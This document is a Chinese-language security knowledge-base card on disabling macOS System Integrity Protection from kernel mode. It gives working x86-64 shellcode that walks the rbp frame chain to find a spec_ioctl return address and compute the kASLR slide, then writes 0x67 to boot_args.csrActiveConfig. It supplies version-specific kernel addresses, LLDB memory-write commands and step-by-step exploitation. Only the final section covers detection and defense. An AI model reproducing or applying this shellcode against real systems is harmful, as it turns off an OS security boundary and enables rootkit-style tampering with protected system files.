---
id: binary-pwn-kernel-macos-sip-disable-boot-args-csractiveconfig-kaslr-stack-backtrace
title: macOS 内核态禁用 SIP：shellcode 沿 rbp 帧链取栈帧里的 spec_ioctl 内核地址，减无 kASLR 基准得 slide，再经 PE_state.bootArgs+0x498 把 csrActiveConfig 写 0x67（含 CSR_ALLOW_UNRESTRICTED_FS），/System 从不可写变可写
type: scenario
domain: binary
path: binary/pwn/kernel
technique: macos-sip-disable-csractiveconfig-kaslr-stack-backtrace-slide
tags:
- macos
- sip
- csractiveconfig
- boot-args
- kaslr
- kernel
- xnu
- pe-state
- ring0
- shellcode
- defense-evasion
- security-policy-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1405
  verified_at: '2026-12-20T04:58:57+08:00'
  notes: 已对照原文全文与图 02-04 核对：csr_check/csr_get_active_config 读 PE_state.bootArgs.csrActiveConfig、CSR 位掩码表、LLDB 截图（原值 101=0x65，写 0x67 后 echo 1 > /System/testing 成功；原文正文写 103 与截图不符，卡内以截图为准并注明）、rbp 帧链取 spec_ioctl 返回地址 0xffffff800062b101 算 slide、PE_state+0xA0 取 bootArgs、[rax+0x498]=0x67、10.13.6 正式内核对应值均与原文一致；原文未讨论 NVRAM 持久化，卡内已注明。dedup 仅命中自身。
url: /docs/binary/pwn/kernel/binary-pwn-kernel-macos-sip-disable-boot-args-csractiveconfig-kaslr-stack-backtrace/
draft: false
kb_aliases:
- macOS SIP 关闭 内核写 csrActiveConfig
- boot_args csrActiveConfig 0x498
- PE_state bootArgs kASLR slide
- csr_check csr_get_active_config CSR_ALLOW_UNRESTRICTED_FS
- spec_ioctl 栈回溯 kASLR
- XNU rootless 位掩码
- CSR_ALLOW_UNTRUSTED_KEXTS 0x67
---

## 一句话结论

macOS 的 SIP 由 XNU 内核按 `boot_args.csrActiveConfig` 位掩码强制（csr_check → csr_get_active_config 读 `PE_state.bootArgs` 指向的 boot_args）。已有 ring-0 代码执行时，shellcode 沿 rbp 帧链取栈回溯中的内核代码返回地址（如 `spec_ioctl`），减去无 kASLR 基准下该符号地址得到 kASLR slide，再加到 `&PE_state + 0xA0` 得 bootArgs 指针，最后写 `byte [bootArgs + 0x498] = 0x67`（置 CSR_ALLOW_UNRESTRICTED_FS 等位），即可在运行中禁用 SIP——例如 `/System` 目录从「Operation not permitted」变为可写。

## 原理

- SIP 强制点在 XNU `bsd/kern/kern_csr.c`：`syscall_csr_check` 把用户 mask copyin 后调 `csr_check(mask)`；`csr_check` 里 `boot_args *args = (boot_args *)PE_state.bootArgs;`，若 mask 含 CSR_ALLOW_DEVICE_CONFIGURATION 则看 `args->flags & kBootArgsFlagCSRConfigMode`，否则 `csr_get_active_config(&config)`；后者在 `args->flags & kBootArgsFlagCSRActiveConfig` 时取 `*config = args->csrActiveConfig & CSR_VALID_FLAGS`。即实际生效的 SIP 策略就是内核全局 boot_args 里的 `csrActiveConfig` 位掩码。
- `bsd/sys/csr.h` 的位：CSR_ALLOW_UNTRUSTED_KEXTS(1<<0)、CSR_ALLOW_UNRESTRICTED_FS(1<<1)、CSR_ALLOW_TASK_FOR_PID(1<<2)、CSR_ALLOW_KERNEL_DEBUGGER(1<<3)、CSR_ALLOW_APPLE_INTERNAL(1<<4)、CSR_ALLOW_DESTRUCTIVE_DTRACE/CSR_ALLOW_UNRESTRICTED_DTRACE(1<<5)、CSR_ALLOW_UNRESTRICTED_NVRAM(1<<6)、CSR_ALLOW_DEVICE_CONFIGURATION(1<<7)、CSR_ALLOW_ANY_RECOVERY_OS(1<<8)、CSR_ALLOW_UNAPPROVED_KEXTS(1<<9)。置 CSR_ALLOW_UNRESTRICTED_FS 即允许写 /System 等受限路径。
- LLDB 验证（截图 02）：`print ((boot_args *)PE_state.bootArgs)->csrActiveConfig` 显示 101（0x65，无 FS 位）；`print &((boot_args *)PE_state.bootArgs)->csrActiveConfig` → 0xffffff80031ff498；`memory write -s 1 -f x 0xffffff80031ff498 0x67` 后，`echo 1 > /System/testing` 由 "Operation not permitted" 变为成功，`ls -alF` 见 `-rw-r--r-- 1 root wheel /System/testing`。（原文正文写原值 103，截图是 101，本卡以截图为准：0x65→0x67 只是加上了 bit1 CSR_ALLOW_UNRESTRICTED_FS。）
- kASLR：内核有 slide，但已有 ring-0 执行时可直接从当前栈帧回溯取一个内核文本地址算 slide。文章在 dev kernel 的 LLDB backtrace 中取 `kernel.development spec_ioctl` 的 0xffffff800062b101（frame #4，栈帧 #0–#3 为注入代码与 kext 区域），无 kASLR 时内核固定加载在 0xffffff8000200000。shellcode 沿 rbp 链（[rbp] → [rax] → [rax] → [rax+8]）把该内核返回地址读进 rax，`sub rax, 0xffffff800062b101` 得 slide，`add rax, 0xffffff8000e838f8 + 0xA0` 得 `&PE_state.bootArgs`（0xffffff8000e838f8 为 dev kernel 的 PE_state，0xA0 为 bootArgs 字段偏移），`mov rax,[rax]` 取 bootArgs，`mov byte [rax+0x498],0x67` 写 csrActiveConfig，`mov rax,2; pop rbx; ret` 返回。
- 不同内核版本需用 nm 找符号地址，或用调试器引导非开发内核并在同一栈回溯位置标定（例：10.13.6 用 spec_ioctl=0xFFFFFF80004D6EB1、PE_state+0xA0=0xFFFFFF8000C1D1A8+0xA0）。

## 触发条件

- 已有 ring-0 任意代码执行（如借助第三方 kext 的加载器漏洞，本文承接 VirtualBox VBoxDrv 的 LDR_LOAD pfnModuleInit 任意内核函数调用），并知道当前内核版本对应的符号偏移（spec_ioctl、PE_state、bootArgs 偏移 0xA0、csrActiveConfig 偏移 0x498）。
- 触发路径中存在带帧指针的调用链、栈上留有已知内核文本返回地址（文章通过 ioctl → VFS → spec_ioctl 的调用链触发 shellcode，栈帧 #4 即 spec_ioctl）。
- SIP 处于开启状态且 boot_args 带 kBootArgsFlagCSRActiveConfig；修改直接作用于内存中的 boot_args，本文未讨论 NVRAM 持久化（重启后由 boot-args 恢复）。

## 利用步骤

1. 标定符号：LLDB 连内核（KDP）查看当前 `((boot_args *)PE_state.bootArgs)->csrActiveConfig` 与 `&csrActiveConfig` 地址（截图 02：0xffffff80031ff498）；用 nm 或 dev kernel 的栈回溯确定 spec_ioctl 的无 kASLR 基准地址、PE_state 地址（bootArgs 偏移 0xA0）与 csrActiveConfig 偏移 0x498。
2. 编写内核 shellcode：沿 rbp 帧链取栈上的内核返回地址，减基准内核的 spec_ioctl 地址得 slide；slide 加 (&PE_state + 0xA0) 得 bootArgs 指针的地址，解引用得 boot_args，再写 `byte [boot_args + 0x498] = 0x67`。
3. 通过任意 ring-0 执行路径执行 shellcode（文中为 VBoxDrv SUP_IOCTL_LDR_LOAD 的 pfnModuleInit 被内核调用；LLDB 在 pvImageBase 下断点看到 `pushq %rbx` 命中）。
4. 验证：`echo 1 > /System/testing` 由 Operation not permitted 变为成功；`ls -alF /System/testing` 看到 root wheel 文件（截图 02）。

## PoC

```asm
; x86-64，针对 10.13.6_17G65 开发内核（spec_ioctl=0xffffff800062b101, PE_state=0xffffff8000e838f8）
push rbx
mov rax, [rbp]                  ; 第 1 帧
mov rax, [rax]                  ; 第 2 帧
mov rax, [rax]                  ; 第 3 帧
mov rax, [rax + 8]              ; 第 4 帧的内核地址 (spec_ioctl = 0xffffff800062b101)
mov rbx, 0xffffff800062b101
sub qword rax, rbx              ; kASLR slide
mov rbx, 0xffffff8000e838f8 + 0xA0   ; &PE_state.bootArgs
add qword rax, rbx
mov rax, [rax]                  ; bootArgs 指针
mov byte [rax + 0x498], 0x67    ; csrActiveConfig：置 CSR_ALLOW_UNRESTRICTED_FS 等位
mov rax, 2
pop rbx
ret
```

10.13.6 正式内核对应值：`spec_ioctl=0xFFFFFF80004D6EB1`，`&PE_state+0xA0 = 0xFFFFFF8000C1D1A8+0xA0`。

LLDB 手动验证（截图 02）：

```
(lldb) print ((boot_args *)PE_state.bootArgs)->csrActiveConfig     # 101
(lldb) print &((boot_args *)PE_state.bootArgs)->csrActiveConfig    # 0xffffff80031ff498
(lldb) memory write -s 1 -f x 0xffffff80031ff498 0x67
(lldb) c
bash-3.2# echo 1 > /System/testing   # 之前: Operation not permitted；之后成功
```

## 变体与关联

- 前置：同文卡 binary-pwn-kernel-macos-virtualbox-vboxdrv-ioctl-ldr-load-pfnmoduleinit-ring0-code-exec（VirtualBox kext 任意 ring-0 代码执行）。
- 关联：code-analysis-reverse-macos-kernel-debugging-kdk-firewire-lldb-kdp（LLDB/KDP 内核调试环境，含 csrutil 调试启动参数）。
- 变体：kASLR slide 可换成任意已泄漏/已读到的内核文本指针，不必来自栈回溯；也可不用 shellcode，而用 ROP/任意写原语改 csrActiveConfig。
- 边界：改的是内存中的 boot_args 副本，文章未讨论 NVRAM 持久化；影响取决于写入的位掩码（文章只置位到 UNRESTRICTED_FS，可用 /System 写验证）。

## 检测与防御

- 检测：监控内核内存对 boot_args.csrActiveConfig 的写与内核代码注入/未授权 kext 行为；比对运行中的 csrActiveConfig 与 NVRAM boot-args 是否一致；关注 LLDB/KDP 内核调试连接。
- 防御：保持 SIP 启用与 SKEL（阻止未签名 kext 加载）；不安装不必要的第三方 kext；及时升级 macOS；对内核完整性（内核文本/数据改写）做监控。
